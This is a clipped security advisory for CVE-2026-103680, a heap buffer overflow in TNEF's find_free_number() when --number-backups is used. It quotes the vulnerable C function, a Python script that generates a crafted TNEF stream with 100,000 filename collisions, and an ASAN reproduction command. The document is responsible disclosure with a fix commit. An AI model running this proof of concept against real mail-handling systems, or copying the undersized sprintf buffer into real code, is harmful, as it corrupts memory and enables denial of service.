---
title: TNEF <= 1.4.18 HEAP BUFFER OVERFLOW IN FIND_FREE_NUMBER() THROUGH NUMBERED-BACKUP SUFFIX GENERATION
source: https://www.rcesecurity.com/advisories/cve-2026-103680/
source_host: www.rcesecurity.com
clip_date: 2026-12-28T23:58:57+08:00
trace_id: c2c81a52-8cb3-4601-b077-8e3c4fc525d0
content_hash: d0382181fc88ac71b77819c28215e15211fe65de6d8c2e324f4fb710af205210
status: synced
tags: []
series: null
feed_source: RCE Security·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44475244-d011-81a9-887f-fd2384790c2a
ioc:
  cves:
    - CVE-2026-103680
  cwes:
    - CWE-122
  hashes:
    - 881210ddd3fce56b30bacdc0832b3466d45e0462
  domains: []
  tools: []
  techniques: []
---

## ADVISORY INFORMATION

-   **Product**: TNEF
-   **Vendor URL**: [https://github.com/verdammelt/tnef](https://github.com/verdammelt/tnef)
-   **CWE**: Heap-based Buffer Overflow \[CWE-122\]
-   **Date found**: 2026-09-23
-   **Date published**: 2026-12-28
-   **CVSSv4 Score**: 6.9 (CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N)
-   **CVE**: CVE-2026-103680

## CREDITS

This vulnerability was discovered and researched by Julien Ahrens from RCE Security GmbH.

## VERSIONS AFFECTED

TNEF version 1.4.18 and below

## INTRODUCTION

TNEF is a program for unpacking MIME attachments of type “application/ms-tnef”. This is a Microsoft only attachment. TNEF stands “Transport Neutral Encapsulation Format”. Due to the proliferation of Microsoft Outlook and Exchange mail servers, more and more mail is encapsulated into this format. The TNEF program allows one to unpack the attachments which were encapsulated into the TNEF attachment. Thus alleviating the need to use Microsoft Outlook to view the attachment.

(from the vendor’s homepage)

## VULNERABILITY DETAILS

With `--number-backups` enabled, TNEF searches for an unused numbered filename when an attachment’s output name is occupied. `find_free_number()` allocates room for only five decimal digits in the suffix. A crafted TNEF stream can create a base file and files with suffixes.1 through.99999, then request the base name again. The search reaches.100000, and `sprintf()` writes one byte past the allocated buffer. All required files can be created during extraction of the same stream; they do not need to exist beforehand.

In `src/path.c:98-115`, the buffer reserves exactly five bytes for the decimal counter, but `sprintf()` formats an unbounded `int`:

```c
/* finds a filename fname.N where N >= 1 and is not the name of an existing
   filename.  Assumes that fname does not already have such an extension */
char *
find_free_number (const char *fname)
{
    size_t len = (strlen(fname)
                  + 1 /* '.' */
                  + 5 /* big enough for our purposes (i hope) */
                  + 1); /* NULL */
    char *tmp = CHECKED_XMALLOC (char, len);
    int counter = 1;
    do
    {
        sprintf (tmp, "%s.%d", fname, counter++);
    }
    while (file_exists(tmp));
    return tmp;
}
```

At counter `100000`, the generated suffix needs six digits, and the terminating NUL is written one byte beyond the allocated buffer. Larger counters increase the overwrite.

When processing an arbitrary TNEF file via `--number-backups` can trigger heap corruption after causing 100,000 filename collisions within one input.

## PROOF OF CONCEPT

The following Python script creates the base attachment plus `.1` through `.99999` inside one TNEF stream:

```python
#!/usr/bin/env python3
import struct
import sys

def attr(level, typ, name, data):
    return (struct.pack("<BII", level, (typ << 16) | name, len(data))
            + data + struct.pack("<H", sum(data) & 0xffff))

def render():
    return attr(2, 6, 0x9002, b"")

def title(value):
    return attr(2, 1, 0x8010, value + b"\0")

base = b"aaaaaaaaaaaa"
out = sys.stdout.buffer
out.write(struct.pack("<IH", 0x223e9f78, 0))
out.write(render())
out.write(title(base))
for number in range(1, 100000):
    out.write(render())
    out.write(title(base + b"." + str(number).encode()))
out.write(render())
out.write(title(base))
out.write(render())
```

Supply the crafted TNEF stream to an ASAN build of TNEF:

```bash
tnef --file=- --directory="/tmp/test/" --number-backups -K <  /root/numbered-backup-overflow.tnef
```

AddressSanitizer reports a heap-buffer-overflow in `find_free_number()` when the counter reaches `100000`.

## SOLUTION

The vulnerability was fixed upstream in [https://github.com/verdammelt/tnef/commit/881210ddd3fce56b30bacdc0832b3466d45e0462](https://github.com/verdammelt/tnef/commit/881210ddd3fce56b30bacdc0832b3466d45e0462)

## REPORT TIMELINE

-   2026-09-23: Discovery of the vulnerability
-   2026-09-24: Sent vulnerability details to project maintainer
-   2026-09-26: Maintainer response stating they’ll work on a fix
-   2026-10-01: CVE requested from RedHat (responsible CNA)
-   2026-10-01: RedHat assigns CVE-CVE-2026-103680
-   2026-10-01: Maintainer fixes this vulnerability in commit 881210ddd3fce56b30bacdc0832b3466d45e0462
-   2026-12-28: Public Disclosure
